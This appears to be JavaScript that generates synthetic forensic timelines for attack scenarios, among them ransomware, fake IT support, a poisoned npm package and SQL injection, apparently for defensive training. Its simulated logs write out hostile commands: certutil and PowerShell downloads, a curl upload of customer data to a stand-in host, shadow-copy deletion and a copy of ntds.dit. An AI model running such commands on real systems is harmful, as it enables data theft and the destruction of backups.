        x.visit(A, at(16, "09:10:30"), "https://opmanager-download.example.net/", "ManageEngine OpManager - Free download");
        x.got(A, at(16, "09:11:14"), "https://opmanager-download.example.net/files/ManageEngine_OpManager.msi", 21e7);
        x.process(at(16, "09:11:50"), A, sys + "msiexec.exe", `msiexec.exe /i "${msi}"`, DESKTOP);
        x.msi(at(16, "09:12:40"), A, "ManageEngine OpManager", "12.8", "Zoho Corporation");
        x.installed("ManageEngine OpManager", "12.8", "Zoho Corporation", at(16, "09:12:40"), "C:\\Program Files\\ManageEngine\\OpManager\\");
        x.service("OpManagerService", "\"C:\\Program Files\\ManageEngine\\OpManager\\bin\\OpManagerService.exe\"", at(16, "09:12:35"), A, 2, "ManageEngine OpManager");
        x.process(at(16, "09:13:02"), A, temp + "consent.exe", `"${temp}consent.exe"`, sys + "msiexec.exe");
        x.process(at(16, "14:10:05"), A, temp + "AdgNsy.exe", `"${temp}AdgNsy.exe"`, temp + "consent.exe");
        x.connected(at(16, "14:10:08"), A, temp + "AdgNsy.exe", CALL, 443);
        x.sent(temp + "consent.exe", A, at(16, "09:13:05"), at(17, "09:00:00"), 9e6, 3e6);
        x.sent(temp + "AdgNsy.exe", A, at(16, "14:10:08"), at(17, "08:55:00"), 14e6, 4e6);
        for (const [time, name, command] of [["14:30:05", "systeminfo.exe", "systeminfo"], ["14:30:17", "nltest.exe", "nltest /dclist:example"], ["14:30:29", "whoami.exe", "whoami /groups"], ["14:30:41", "net.exe", "net group \"Domain Admins\" /domain"]])
          x.process(at(16, time), A, sys + name, command, CMD);
        x.domainAccount(DA, A, at(16, "15:00:04"), "Domain Admins", 512, 4728);
        x.domainAccount(EA, A, at(16, "15:01:12"), "Enterprise Admins", 519, 4756);
        x.signIn(at(17, "09:30:05"), EA, 10, "10.0.0.31"); x.session(EA, at(17, "09:30:12"), at(17, "22:05:00"), "10.0.0.31");
        x.user(EA).hand.push("filezilla.exe", "locker.exe", "wbadmin.exe");
        x.process(at(17, "09:41:00"), EA, sys + "wbadmin.exe", "wbadmin start backup -backupTarget:\\\\127.0.0.1\\C$\\ProgramData -include:C:\\Windows\\NTDS\\ntds.dit,C:\\Windows\\System32\\config\\SYSTEM,C:\\Windows\\System32\\config\\SECURITY -quiet", CMD);
        x.service("RustDesk", "\"C:\\Program Files\\RustDesk\\rustdesk.exe\" --service", at(17, "09:55:20"), EA, 2, "RustDesk Service");
        x.installed("RustDesk", "1.3.9", "Purslane Ltd", at(17, "09:55:20"), "C:\\Program Files\\RustDesk\\");
        x.rustdesk([{ t: at(17, "10:02:00"), from: "198.51.100.91:52100" }, { t: at(17, "21:05:00"), from: "198.51.100.91:52988" }]);
        x.got(EA, at(17, "10:54:30"), "https://downloads.example.com/FileZilla_win64-setup.exe", 12e6);
        x.installed("FileZilla", "3.68.1", "Tim Kosse", at(17, "10:57:05"), zilla, EA);
        x.filezilla(EA, [{ host: "203.0.113.141", port: 22, protocol: 1, user: "store" }]);
        x.sent(zilla + "fzsftp.exe", EA, at(17, "11:00:20"), at(17, "16:40:00"), 75e9, 4e8);
        x.process(at(17, "21:40:00"), EA, "C:\\ProgramData\\locker.exe", "locker.exe -p=\"C:\\Example Ltd\" -n=15", CMD);
      },
    },
    // This one joins two reported campaigns. No report said what starts the program again, so here nothing does.
    {
      id: "helpdesk", title: "IT support calls on Teams (Quick Assist)", days: "19 March", tag: "Fake IT support",
      line: "A flood of mail, then a helpful call from \"IT\". Nobody breaks in: a person is talked into giving control. Modelled on reports of Teams calls, 2025 and 2026.",
      took: [19, 10, /^$/],
      steps: [
        ["Thu 19 Mar, 10:00", "s.sample's mailbox fills with sign-up mail: Outlook takes in about 240 MB. A Teams call from \"IT support\" follows. Of the call the drive keeps only that Teams was running."],
        ["10:14", "Quick Assist is started, and the caller is given control."],
        ["10:17", "The browser opens a page made to look like the company's own, which asks for the mail password."],
        ["10:20", "Update.msi is downloaded and installed into the profile under the name CrossDeviceService, then the download is deleted."],
        ["10:21", "It puts a file hostfxr.dll beside a real Microsoft .NET program, which loads it when it starts."],
        ["10:25", "The program looks up names of a type used for mail (MX) again and again: the orders come and go as DNS questions, not as web traffic."],
        ["11:00", "By now Quick Assist has sent about 200 MB. Nothing that would start CrossDeviceService again is on this drive."],
      ],
      tell() {
        const QA = "Program Files\\WindowsApps\\MicrosoftCorporationII.QuickAssist_2.0.32.0_x64__8wekyb3d8bbwe", APP = local(S) + "\\Microsoft\\CrossDeviceService";
        server({ end: 20 });
        add(QA, "QuickAssist.exe", 12e5, "2025-08-08 10:00:00");
        add(local(S) + "\\Temp\\QuickAssist\\EBWebView\\Default", "History", 160e3, d(3, "14:02:10"), d(19, "10:47:40"));
        // The help desk used Quick Assist on 3 March too, and Teams and Phone Link update themselves inside the profile.
        ran("quickassist.exe", d(3, "14:02:00"), d(19, "10:14:05"));
        add(local(S) + "\\Microsoft\\WindowsApps", "ms-teams.exe", 3e5, "2025-05-05 09:00:00", d(12, "08:41:00"));
        ran("ms-teams.exe", "2025-05-05 09:05:00", d(19, "10:05:10"));
        add(local(S) + "\\Microsoft\\PhoneLink\\1.25.0", "PhoneExperienceHost.exe", 9e5, d(10, "08:12:00"));
        add(local(S) + "\\Microsoft\\Outlook", "s.sample@example.com.ost", 34e8, "2022-02-02 09:20:00", d(19, "10:12:00"));
        add(home(S) + "\\Downloads", "Update.msi", 48e6, d(19, "10:19:50"), d(19, "10:19:50"), "", "gone", d(19, "10:30:40"));
        add(APP, "CrossDeviceService.exe", 15e4, d(19, "10:20:31")); add(APP, "CrossDeviceService.dll", 21e4, d(19, "10:20:31"));
        add(APP, "hostfxr.dll", 37e4, d(19, "10:21:02"));
        ran("crossdeviceservice.exe", d(19, "10:21:30"));
      },
      left(x) {
        const sys = "C:\\Windows\\System32\\", app = `C:\\${local(S)}\\Microsoft\\CrossDeviceService\\`, exe = app + "CrossDeviceService.exe", msi = `C:\\${home(S)}\\Downloads\\Update.msi`;
        const qa = "C:\\Program Files\\WindowsApps\\MicrosoftCorporationII.QuickAssist_2.0.32.0_x64__8wekyb3d8bbwe\\QuickAssist.exe", edge = "C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe";
        x.actor = S;
        x.user(S).hand.push("quickassist.exe", "crossdeviceservice.exe");
        x.process(at(3, "14:02:00"), S, qa, `"${qa}"`, DESKTOP);
        x.assist(S, at(3, "14:03:10"), at(3, "14:19:00"));
        x.visit(S, at(19, "10:00:40"), "https://mail.example.com/inbox", "Inbox (487) - Confirm your subscription");
        x.sent(edge, S, at(19, "10:00:00"), at(19, "10:12:00"), 2e6, 9e7);
        x.sent("C:\\Program Files\\Microsoft Office\\root\\Office16\\outlook.exe", S, at(19, "10:00:00"), at(19, "10:30:00"), 1e6, 24e7);
        x.process(at(19, "10:14:05"), S, qa, `"${qa}"`, DESKTOP);
        x.sent(qa, S, at(19, "10:14:10"), at(19, "10:48:00"), 2.1e8, 14e6);
        x.assist(S, at(19, "10:15:20"), at(19, "10:47:40"));
        x.visit(S, at(19, "10:17:20"), "https://mail-filter.example.net/sso", "Example Ltd - Sign in to update your mail filter");
        x.visit(S, at(19, "10:19:30"), "https://mail-filter.example.net/done", "Mail filter updated - install the fix");
        x.got(S, at(19, "10:19:44"), "https://mail-filter.example.net/files/Update.msi", 48e6);
        x.process(at(19, "10:20:05"), S, sys + "msiexec.exe", `msiexec.exe /i "${msi}" /qn`, DESKTOP);
        x.msi(at(19, "10:20:36"), S, "CrossDeviceService", "1.25.0", "Example Signing Ltd");
        x.installed("CrossDeviceService", "1.25.0", "Example Signing Ltd", at(19, "10:20:36"), app, S);
        x.process(at(19, "10:21:30"), S, exe, `"${exe}"`, sys + "msiexec.exe");
        for (let i = 0; i < 12; i++) x.looks(at(19, "10:25:00") + i * 97, S, exe, `${"kbxqmpzr".slice(i % 5)}${i}.sync.example.net`, "type: 15 mx.sync.example.net;");
        x.sent(exe, S, at(19, "10:25:00"), at(19, "18:00:00"), 6e6, 4e6);
      },
    },
    {
      id: "package", title: "A developer's package install (npm)", days: "24 to 25 March", tag: "Poisoned package",
      line: "A library the project uses was published with something extra for a few hours. An ordinary install runs it. Modelled on reports of the npm axios compromise, March 2026.",
      took: [24, 8, /^$/],
      steps: [
        ["Tue 24 Mar, 08:42", "j.example runs npm install in the shop-site project. A new dependency, example-crypto-helper, comes with it."],
        ["08:42", "As part of installing, node runs the package's setup.js, which starts cmd.exe."],
        ["08:42", "PowerShell is copied to ProgramData\\wt.exe, so that it looks like Windows Terminal."],
        ["08:42", "A script in Temp, run with cscript, starts a PowerShell script with that copy. Both scripts delete themselves."],
        ["08:42", "system.bat is left in ProgramData, and a Run value named MicrosoftUpdate starts it at every sign-in."],
        ["08:43", "wt.exe calls an outside server on port 8000."],
        ["08:44", "The package takes away its own traces: setup.js is deleted from node_modules."],
        ["Wed 25 Mar, 08:55", "At the next sign-in system.bat runs and wt.exe asks the same server for more. No new file is written."],
      ],
      tell() {
        const SITE = home(J) + "\\source\\shop-site", MOD = SITE + "\\node_modules", BAD = MOD + "\\example-crypto-helper", TEMP = local(J) + "\\Temp", TERM = "Program Files\\WindowsApps\\Microsoft.WindowsTerminal_1.22.0.0_x64__8wekyb3d8bbwe", CACHE = local(J) + "\\npm-cache\\_logs";
        server({ end: 26 });
        add("Program Files\\nodejs", "node.exe", 7e7, "2025-03-03 10:00:00");
        add(roam(J) + "\\Microsoft\\Windows\\PowerShell\\PSReadLine", "ConsoleHost_history.txt", 900, "2025-03-03 10:20:00", d(24, "08:41:50"));
        add(SITE, "package.json", 900, "2025-03-03 10:10:00", d(17, "09:05:00"));
        add(SITE, "package-lock.json", 2e5, "2025-03-03 10:12:00", d(24, "08:42:40"));
        // Ordinary installs: another package's install step runs node on 17 March.
        add(MOD + "\\esbuild", "install.js", 1e4, d(17, "09:05:30"));
        ran("node.exe", "2025-03-03 10:11:00", d(24, "08:42:12"));
        add(CACHE, "2026-03-24T08_42_05_000Z-debug-0.log", 3e4, d(24, "08:42:05"), d(24, "08:42:44"));
        add(MOD + "\\example-http", "package.json", 2100, d(24, "08:42:10"));
        add(BAD, "package.json", 700, d(24, "08:42:11"), d(24, "08:44:02"));
        add(BAD, "setup.js", 4200, d(24, "08:42:11"), d(24, "08:42:11"), "", "gone", d(24, "08:44:00"));
        ran("cmd.exe", "2023-01-01 10:02:00", d(25, "08:55:04"));
        add(PD, "wt.exe", 45e4, d(24, "08:42:17")); ranAt(PD, "wt.exe", d(24, "08:42:24"), d(25, "08:55:06"));
        add(TERM, "wt.exe", 3e5, "2025-10-10 10:00:00"); ranAt(TERM, "wt.exe", "2025-10-10 10:05:00", d(19, "16:20:00"));
        add(TEMP, "5810417.vbs", 1100, d(24, "08:42:19"), d(24, "08:42:19"), "", "gone", d(24, "08:42:33"));
        add(TEMP, "5810417.ps1", 8600, d(24, "08:42:21"), d(24, "08:42:21"), "", "gone", d(24, "08:42:34"));
        ran("cscript.exe", d(24, "08:42:20"));
        add(PD, "system.bat", 320, d(24, "08:42:28"));
      },
      left(x) {
        const sys = "C:\\Windows\\System32\\", node = "C:\\Program Files\\nodejs\\node.exe", npm = "C:\\Program Files\\nodejs\\node_modules\\npm\\bin\\npm-cli.js", term = "C:\\ProgramData\\wt.exe";
        const temp = `C:\\${local(J)}\\Temp\\`, site = `C:\\${home(J)}\\source\\shop-site`, host = "updates.example.net", address = "198.51.100.140";
        x.actor = J;
        x.user(J).hand.push("cmd.exe", "node.exe", "wt.exe");
        x.history(J, ["cd source\\shop-site", "git pull", "npm install", "npm run dev"]);
        x.process(at(17, "09:05:20"), J, node, `"${node}" "${npm}" install`, CMD);
        x.process(at(17, "09:05:31"), J, node, "node install.js", CMD);
        x.process(at(24, "08:42:05"), J, node, `"${node}" "${npm}" install`, CMD);
        x.process(at(24, "08:42:12"), J, node, "node setup.js", node);
        x.process(at(24, "08:42:14"), J, CMD, `cmd.exe /d /s /c "cd ${site}"`, node);
        x.process(at(24, "08:42:17"), J, CMD, `cmd.exe /c copy ${sys}WindowsPowerShell\\v1.0\\powershell.exe ${term}`, node);
        x.process(at(24, "08:42:20"), J, sys + "cscript.exe", `cscript.exe //nologo ${temp}5810417.vbs`, CMD);
        x.process(at(24, "08:42:24"), J, term, `${term} -File ${temp}5810417.ps1`, sys + "cscript.exe");
        x.shell(at(24, "08:42:26"), J, "Set-Content C:\\ProgramData\\system.bat 'rem made up'");
        x.starts(J, "MicrosoftUpdate", "C:\\ProgramData\\system.bat", at(24, "08:42:30"));
        x.looks(at(24, "08:43:01"), J, term, host, address + ";");
        x.connected(at(24, "08:43:02"), J, term, address, 8000, host);
        x.sent(term, J, at(24, "08:43:02"), at(24, "17:30:00"), 9e6, 3e6);
        x.signIn(at(25, "08:54:50"), J, 2, "127.0.0.1", "FS01");
        x.process(at(25, "08:55:04"), J, CMD, "cmd.exe /c \"C:\\ProgramData\\system.bat\"", DESKTOP);
        x.process(at(25, "08:55:06"), J, term, `${term} -WindowStyle Hidden`, CMD);
        x.shell(at(25, "08:55:08"), J, `Invoke-RestMethod http://${host}:8000/start`);
        x.connected(at(25, "08:55:09"), J, term, address, 8000, host);
        x.sent(term, J, at(25, "08:55:09"), at(25, "17:30:00"), 5e6, 2e6);
      },
    },
    {
      id: "backup", title: "A VPN sign-in, then the backups (Akira)", days: "22 March", tag: "Ransomware",
      line: "An account the firewall uses is signed in with from the VPN, on the backup server. Passwords, copies out, then nothing left to restore. Modelled on reports of SonicWall and Akira, 2025.",
      took: [22, 2, /\\(HR|Payroll|Finance)\\/],
      steps: [
        ["Sun 22 Mar, 01:05", "svc_ldap, an account for the firewall that nobody types in, signs in by Remote Desktop from 10.212.134.201, in the VPN's range, for the first time."],
        ["01:20", "An OpenSSH server is installed from an .msi in ProgramData, and AnyDesk is set up as a service."],
        ["01:35", "A script, veeam-get-creds.ps1, reads the passwords the backup program has stored. It is then deleted."],
        ["02:10", "Two drivers, rwdrv.sys and hlpdrv.sys, are put in a Temp folder and set up as services. Such drivers are used to stop security software."],
        ["02:15", "Defender is switched off."],
        ["02:30", "WinRAR packs the HR, payroll and finance folders and FileZilla sends the archive out."],
        ["03:12", "The backup files are deleted, the Security and System logs are cleared and the shadow copies removed. Copies of the two logs from the evening before are still with the backup agent."],
        ["03:20", "locker.exe encrypts files, which end .akira, with akira_readme.txt in each folder."],
      ],
      tell() {
        const TEMP = local(L) + "\\Temp", ZIL = "Program Files\\FileZilla FTP Client", VBK = "Backups\\Veeam\\Nightly", VEEAM = PD + "\\Veeam\\Backup", SSH = "Program Files\\OpenSSH";
        server({ end: 23, cleared: d(22, "03:12:05"), saved: d(21, "18:05:00") });
        profile(L, d(22, "01:05:40"), d(22, "03:30:00"));
        add("Program Files\\Veeam\\Backup and Replication\\Backup", "Veeam.Backup.Service.exe", 4e6, "2024-02-02 17:30:00");
        add(VEEAM, "Svc.VeeamBackup.log", 8e6, "2024-02-02 17:40:00", d(22, "03:10:00"));
        add(PD, "OpenSSH-Win64.msi", 5e6, d(22, "01:19:30")); add(SSH, "sshd.exe", 9e5, d(22, "01:20:10")); ran("sshd.exe", d(22, "01:20:30"), d(22, "03:25:00"));
        add("Program Files (x86)\\AnyDesk", "AnyDesk.exe", 53e5, d(22, "01:23:00")); ran("anydesk.exe", d(22, "01:23:20"), d(22, "03:28:00"));
        add(PD, "veeam-get-creds.ps1", 3100, d(22, "01:34:40"), d(22, "01:34:40"), "", "gone", d(22, "01:48:00"));
        ran("powershell.exe", "2023-01-01 10:00:00", d(22, "03:15:00"));
        add(TEMP, "rwdrv.sys", 4e4, d(22, "02:09:40")); add(TEMP, "hlpdrv.sys", 2e4, d(22, "02:09:41"));
        add("Program Files\\WinRAR", "WinRAR.exe", 3e6, "2024-05-05 10:00:00"); ran("winrar.exe", d(22, "02:30:00"));
        add(PD, "share.rar", 21e8, d(22, "02:30:10"), d(22, "02:52:00"), "", "gone", d(22, "03:09:00"));
        add(ZIL, "filezilla.exe", 4e6, d(22, "02:53:00")); add(ZIL, "fzsftp.exe", 8e5, d(22, "02:53:00"));
        ran("filezilla.exe", d(22, "02:54:00")); ran("fzsftp.exe", d(22, "02:54:20"), d(22, "03:05:00"));
        add(roam(L) + "\\FileZilla", "recentservers.xml", 700, d(22, "02:54:10"), d(22, "03:05:00"));
        // The nightly job's files. The last ones are deleted.
        for (const day of [18, 19, 20, 21]) add(VBK, `FS01-nightly-2026-03-${two(day)}.vbk`, 4.2e10, d(day, "18:00:20"), d(day, "18:40:00"), "", "gone", d(22, "03:10:30"));
        add(VBK, "FS01-nightly.vbm", 9e4, "2024-02-02 18:00:00", d(21, "18:40:00"), "", "gone", d(22, "03:10:32"));
        ran("wevtutil.exe", d(22, "03:12:02")); ran("vssadmin.exe", d(22, "03:14:00"));
        add(PD, "locker.exe", 1e6, d(22, "03:18:00")); ran("locker.exe", d(22, "03:20:00"));
        lock(22, "03:20:10", /\\(Finance|Customers)\\/, 4, ".akira", "akira_readme.txt");
      },
      left(x) {
        const sys = "C:\\Windows\\System32\\", temp = `C:\\${local(L)}\\Temp\\`, ssh = "C:\\Program Files\\OpenSSH\\", any = "C:\\Program Files (x86)\\AnyDesk\\AnyDesk.exe", zilla = "C:\\Program Files\\FileZilla FTP Client\\", POOL = "10.212.134.201", rar = "C:\\Program Files\\WinRAR\\WinRAR.exe";
        x.actor = L;
        x.owners = { "sshd.exe": "SYSTEM" };
        // Ordinary: the administrator by Remote Desktop from inside, earlier in the week.
        x.signIn(at(18, "10:05:12"), A, 10, "10.0.0.15"); x.session(A, at(18, "10:05:14"), at(18, "10:31:00"), "10.0.0.15");
        x.signIn(at(22, "01:05:20"), L, 3, POOL, "WIN-V8M2QK1TJ0A"); x.signIn(at(22, "01:05:38"), L, 10, POOL);
        x.session(L, at(22, "01:05:40"), at(22, "03:30:00"), POOL); x.reached(L, POOL, at(22, "01:05:20"), 9);
        x.user(L).hand.push("winrar.exe", "filezilla.exe", "locker.exe");
        x.msi(at(22, "01:20:12"), L, "OpenSSH", "9.8.1.0", "Microsoft Corporation");
        x.service("sshd", `"${ssh}sshd.exe"`, at(22, "01:20:20"), L, 2, "OpenSSH SSH Server");
        x.service("AnyDesk", `"${any}" --service`, at(22, "01:23:05"), L, 2, "AnyDesk Service");
        x.installed("AnyDesk", "ad 9.0", "AnyDesk Software GmbH", at(22, "01:23:04"), "C:\\Program Files (x86)\\AnyDesk\\");
        x.shell(at(22, "01:35:02"), L, "# C:\\ProgramData\\veeam-get-creds.ps1\nGet-VBRCredentials | Select-Object Name, Description");
        x.driverService("rwdrv", temp + "rwdrv.sys", at(22, "02:10:05"), L);
        x.driverService("hlpdrv", temp + "hlpdrv.sys", at(22, "02:10:09"), L);
        // Their SHA-1s here are made up, so no list of harmful drivers knows them.
        x.driver(temp + "rwdrv.sys", at(22, "02:10:05"), "5d0c9a4e7b1f83260ad4e19c7f52b8d36a0e14c9", { DriverInBox: "0", Service: "rwdrv" });
        x.driver(temp + "hlpdrv.sys", at(22, "02:10:09"), "c48e17b92d3f60a5814b0e7d9a2c35f1486bd07a", { DriverInBox: "0", Service: "hlpdrv" });
        x.defenderOff(at(22, "02:15:00"));
        x.process(at(22, "02:30:00"), L, rar, "WinRAR.exe a C:\\ProgramData\\share.rar \"C:\\Example Ltd\\HR\" \"C:\\Example Ltd\\Payroll\" \"C:\\Example Ltd\\Finance\"", DESKTOP);
        x.filezilla(L, [{ host: "203.0.113.151", port: 22, protocol: 1, user: "store" }]);
        x.sent(zilla + "fzsftp.exe", L, at(22, "02:54:20"), at(22, "03:05:00"), 21e8, 2e7);
        x.sent(ssh + "sshd.exe", "SYSTEM", at(22, "01:20:30"), at(22, "03:25:00"), 3e6, 1e6);
        x.cleared(L, at(22, "03:12:05"));
        x.shell(at(22, "03:14:00"), L, "Get-WmiObject Win32_ShadowCopy | Remove-WmiObject");
        x.command(at(22, "03:14:10"), L, sys + "vssadmin.exe", "vssadmin delete shadows /all /quiet", CMD);
        x.process(at(22, "03:20:00"), L, "C:\\ProgramData\\locker.exe", "locker.exe -p=\"C:\\Example Ltd\" -n=15", CMD);
      },
    },
    {
      id: "sqli", title: "A search box that talks to the database (SQL injection)", days: "13 to 14 March", tag: "SQL injection",
      line: "Words typed into the staff web site's search reach SQL Server as orders, and the database is told to run programs. Modelled on public reports of SQL injection attacks in general.",
      took: [13, 23, /\\(Customers|Finance)\\/],
      steps: [
        ["Fri 13 Mar, 22:40", "An address outside sends long, odd values to the site's search page, again and again. The server answers many with an error, then stops."],
        ["23:02", "SQL Server's xp_cmdshell setting is switched on, and the database starts cmd.exe. It looks round: whoami, ipconfig, net."],
        ["23:09", "certutil fetches a tool that gets the rights of the system, PrintSpoofer64.exe, into Users\\Public, and it is run."],
        ["23:16", "A program, sqlassist.exe, is put in ProgramData\\SqlAssist with a scheduled task that starts it with the machine."],
        ["23:25", "A second way in: a page, Help.aspx, is written into the web site and used for orders."],
        ["23:34", "bcp and sqlcmd copy customer tables out of the database into Windows\\Temp."],
        ["23:41", "7-Zip packs the copies, curl sends the archive out, and the archive and copies are deleted."],
      ],
      tell() {
        const SQL = "Program Files\\Microsoft SQL Server\\MSSQL15.MSSQLSERVER\\MSSQL", TOOLS = "Program Files\\Microsoft SQL Server\\Client SDK\\ODBC\\170\\Tools\\Binn", KIT = PD + "\\SqlAssist";
        server({ end: 15, web: [14, { 13: 22e6 }] });
        add(SQL + "\\Binn", "sqlservr.exe", 5e5, "2024-02-02 16:00:00");
        add(SQL + "\\Log", "ERRORLOG", 4e5, "2026-01-05 03:00:00", d(13, "23:41:00"));
        for (const name of ["bcp.exe", "sqlcmd.exe"]) add(TOOLS, name, 2e5, "2024-02-02 16:00:00");
        compiled(d(13, "23:25:20"));
        ran("cmd.exe", "2023-01-01 10:02:00", d(13, "23:41:30")); ran("powershell.exe", "2023-01-01 10:00:00", d(13, "23:15:40"));
        ["whoami.exe", "ipconfig.exe", "net.exe"].forEach((program, i) => ran(program, d(13, `23:0${3 + i}:1${i}`)));
        ran("certutil.exe", d(13, "23:09:10"));
        add(PUB, "PrintSpoofer64.exe", 28e3, d(13, "23:09:14")); ran("printspoofer64.exe", d(13, "23:11:02"));
        add(KIT, "sqlassist.exe", 8e6, d(13, "23:16:05")); ran("sqlassist.exe", d(13, "23:17:10"), d(14, "06:00:00"));
        add(TASKS, "SqlAssist Check", 3100, d(13, "23:18:00"));
        add(PORTAL, "Help.aspx", 2100, d(13, "23:25:02"));
        ran("bcp.exe", d(13, "23:34:05"), d(13, "23:36:10")); ran("sqlcmd.exe", d(13, "23:33:20"));
        add(WTEMP, "customers.csv", 62e6, d(13, "23:34:40"), d(13, "23:35:10"), "", "gone", d(13, "23:44:00"));
        add(WTEMP, "accounts.csv", 14e6, d(13, "23:36:15"), d(13, "23:36:30"), "", "gone", d(13, "23:44:05"));
        add(WTEMP, "portal_data.7z", 21e6, d(13, "23:41:05"), d(13, "23:41:40"), "", "gone", d(13, "23:44:10"));
        ran("7z.exe", d(13, "23:41:00")); ran("curl.exe", d(13, "23:42:00"));
      },
      left(x) {
        const sys = "C:\\Windows\\System32\\", temp = "C:\\Windows\\Temp\\", WHO = "MSSQLSERVER", CALL = "203.0.113.90";
        const sql = "C:\\Program Files\\Microsoft SQL Server\\MSSQL15.MSSQLSERVER\\MSSQL\\Binn\\sqlservr.exe", tools = "C:\\Program Files\\Microsoft SQL Server\\Client SDK\\ODBC\\170\\Tools\\Binn\\", spoof = "C:\\Users\\Public\\PrintSpoofer64.exe", kit = "C:\\ProgramData\\SqlAssist\\sqlassist.exe";
        x.actor = "SYSTEM";
        x.sqlSetting(at(13, "23:02:10"), "xp_cmdshell", 0, 1);
        [["23:03:10", "whoami.exe", "whoami"], ["23:04:11", "ipconfig.exe", "ipconfig /all"], ["23:05:12", "net.exe", "net group \"Domain Admins\" /domain"]].forEach(([time, name, words]) => {
          x.process(at(13, time), WHO, CMD, `cmd.exe /c ${words}`, sql);
          x.process(at(13, time) + 1, WHO, sys + name, words, CMD);
        });
        x.process(at(13, "23:09:10"), WHO, CMD, "cmd.exe /c certutil -urlcache -f https://files.example.net/tools/ps.txt " + spoof, sql);
        x.process(at(13, "23:09:11"), WHO, sys + "certutil.exe", `certutil -urlcache -f https://files.example.net/tools/ps.txt ${spoof}`, CMD);
        x.process(at(13, "23:11:02"), WHO, spoof, "PrintSpoofer64.exe -i -c cmd", CMD);
        x.shell(at(13, "23:15:40"), "SYSTEM", `Invoke-WebRequest https://files.example.net/sqlassist.exe -OutFile ${kit}`);
        x.task("SqlAssist Check", { who: "SYSTEM", command: kit, args: "connect tunnel.example.net:443", trigger: "startup" });
        x.process(at(13, "23:17:10"), "SYSTEM", kit, "sqlassist.exe connect tunnel.example.net:443", sys + "svchost.exe");
        x.process(at(13, "23:33:20"), WHO, tools + "sqlcmd.exe", "sqlcmd -E -Q \"SELECT name FROM sys.databases\"", CMD);
        x.process(at(13, "23:34:05"), WHO, tools + "bcp.exe", `bcp Portal.dbo.Customers out ${temp}customers.csv -c -T`, CMD);
        x.process(at(13, "23:36:10"), WHO, tools + "bcp.exe", `bcp Portal.dbo.Accounts out ${temp}accounts.csv -c -T`, CMD);
        x.process(at(13, "23:41:00"), "SYSTEM", "C:\\Program Files\\7-Zip\\7z.exe", `7z.exe a ${temp}portal_data.7z ${temp}customers.csv ${temp}accounts.csv`, CMD);
        x.process(at(13, "23:42:00"), "SYSTEM", sys + "curl.exe", `curl.exe -T ${temp}portal_data.7z https://files.example.net/in/`, CMD);
        x.sent(sys + "curl.exe", "SYSTEM", at(13, "23:42:00"), at(13, "23:43:30"), 22e6, 2e5);
        x.sent(kit, "SYSTEM", at(13, "23:17:10"), at(14, "06:00:00"), 3e6, 1e6);
        // The web site's own log. The odd values are only letters and signs: they would do nothing anywhere.
        const from = "198.51.100.144", search = "/Portal/Search.aspx", page = "/Portal/Help.aspx", odd = { ip: from, page: search };
        x.served(12, [], 3000);
        x.served(13, [{ ...odd, t: "22:40:10", query: "q=%27%27%27%27%27%27%27%27", status: 500, times: 12, every: 9 }, { ...odd, t: "22:44:02", query: "q=%27+information_schema+%27%27%27", status: 500, times: 8, every: 13 },
          { ...odd, t: "22:49:30", query: "q=%27%27+UNI+SEL+%27%27%27%27%27", status: 500, times: 15, every: 7 }, { ...odd, t: "22:56:40", query: "q=%27%27+%40%40version+%27%27", status: 200, times: 4, every: 20 },
          { ip: from, ua: "python-requests/2.31.0", t: "23:25:40", page }, { ip: from, ua: "python-requests/2.31.0", t: "23:26:10", method: "POST", page, times: 34, every: 25 }], 3000);
        x.served(14, [], 3000);
      },
    },
    // The next two are not the Windows drive: each has ``nix`` in place of ``tell`` and ``left``.
    {
      id: "roller", title: "A blog that runs commands (Apache Roller)", days: "14 to 15 December", tag: "Linux server", linux: true,
      line: "A flaw in a Linux blog server lets one request run commands. Then come a miner, a password used again and a new administrator. Modelled on reports of attacks on Apache Roller (CVE-2026-129448), November 2026.",
      steps: [
        ["Mon 14 Dec, 03:05", "An address outside reads the blog, then sends data to its XML-RPC page, roller-services/xmlrpc, where the flaw is. The server answers 500, then 200. The log keeps no more than that."],
        ["03:09", "The blog's own account, tomcat, runs commands: id, uname and a look at the password file. It reads the blog's settings, which hold a database password."],
        ["03:20", "A program is fetched into a hidden folder, /tmp/.x, made able to run and started: it mines cryptocurrency. A line is put in tomcat's crontab so that it comes back."],
        ["Tue 15 Dec, 02:10", "The same address signs in over SSH as m.madeup, the administrator, with a password. It is not the machine's usual address for m.madeup."],
        ["02:14", "With sudo, an account named support is made and put in the sudo group, and a key is added to root's authorized_keys."],
        ["02:22", "m.madeup's account goes on to the database server, 10.0.0.20, over SSH and copies the blog's database off."],
        ["02:41", "The history is switched off, and the sign-in records in wtmp and syslog are emptied."],
      ],
      nix() {
        const BLOG = "/opt/tomcat/webapps/roller", weblog = made("weblog"), linux = made("linux"), list = [], logs = [];
        const file = (path, bytes, changed, created = changed, mode) => list.push([path, bytes, changed, created, mode]);
        // An ordinary small web server, set up in April 2024.
        const old = "2024-04-02 09:14:00";
        for (const name of ["passwd", "group", "shadow", "sudoers", "crontab", "hosts", "hostname", "fstab", "ssh/sshd_config", "nginx/nginx.conf", "nginx/sites-enabled/blog", "systemd/system/tomcat.service", "logrotate.d/tomcat", "cron.d/certbot", "cron.daily/blog-backup"])
          file("/etc/" + name, between(200, 6000), name === "shadow" || name === "passwd" || name === "group" ? dec(15, "02:14:40") : old, old, name === "shadow" ? "-rw-r-----" : undefined);
        for (const name of ["bash", "cat", "curl", "ssh", "sudo", "tar", "find", "chmod", "useradd", "truncate", "mysqldump", "scp", "gzip", "id", "uname"]) file("/usr/bin/" + name, between(3e4, 2e6), old, old, "-rwxr-xr-x");
        for (const name of ["bootstrap.jar", "tomcat-juli.jar", "commons-daemon.jar"]) file("/opt/tomcat/bin/" + name, between(2000, 3e4), old, old, "-rwxr-x---");
        for (const name of ["server.xml", "web.xml", "context.xml", "tomcat-users.xml"]) file("/opt/tomcat/conf/" + name, between(2000, 9000), old);
        file(BLOG + "/WEB-INF/classes/roller-custom.properties", 1900, "2025-06-10 11:00:00", old);
        for (let i = 0; i < 40; i++) file(`${BLOG}/WEB-INF/lib/module${between(10, 99)}-${i}.jar`, between(2e4, 4e6), old);
        for (let i = 0; i < 120; i++) { const when = `2025-${two(between(1, 12))}-${between(10, 28)} ${clock(between(9, 17))}`; file(`/opt/tomcat/uploads/blog/photo_${between(1000, 9999)}_${i}.jpg`, between(2e4, 3e6), when); }
        for (let day = 1; day <= 15; day++) file(`/var/backups/blog/blog-2026-12-${two(day)}.sql.gz`, between(4e6, 9e6), dec(day, "02:00:40"));
        file("/var/lib/roller/search-index/segments_2", 4e4, dec(15, "01:00:00"), old);
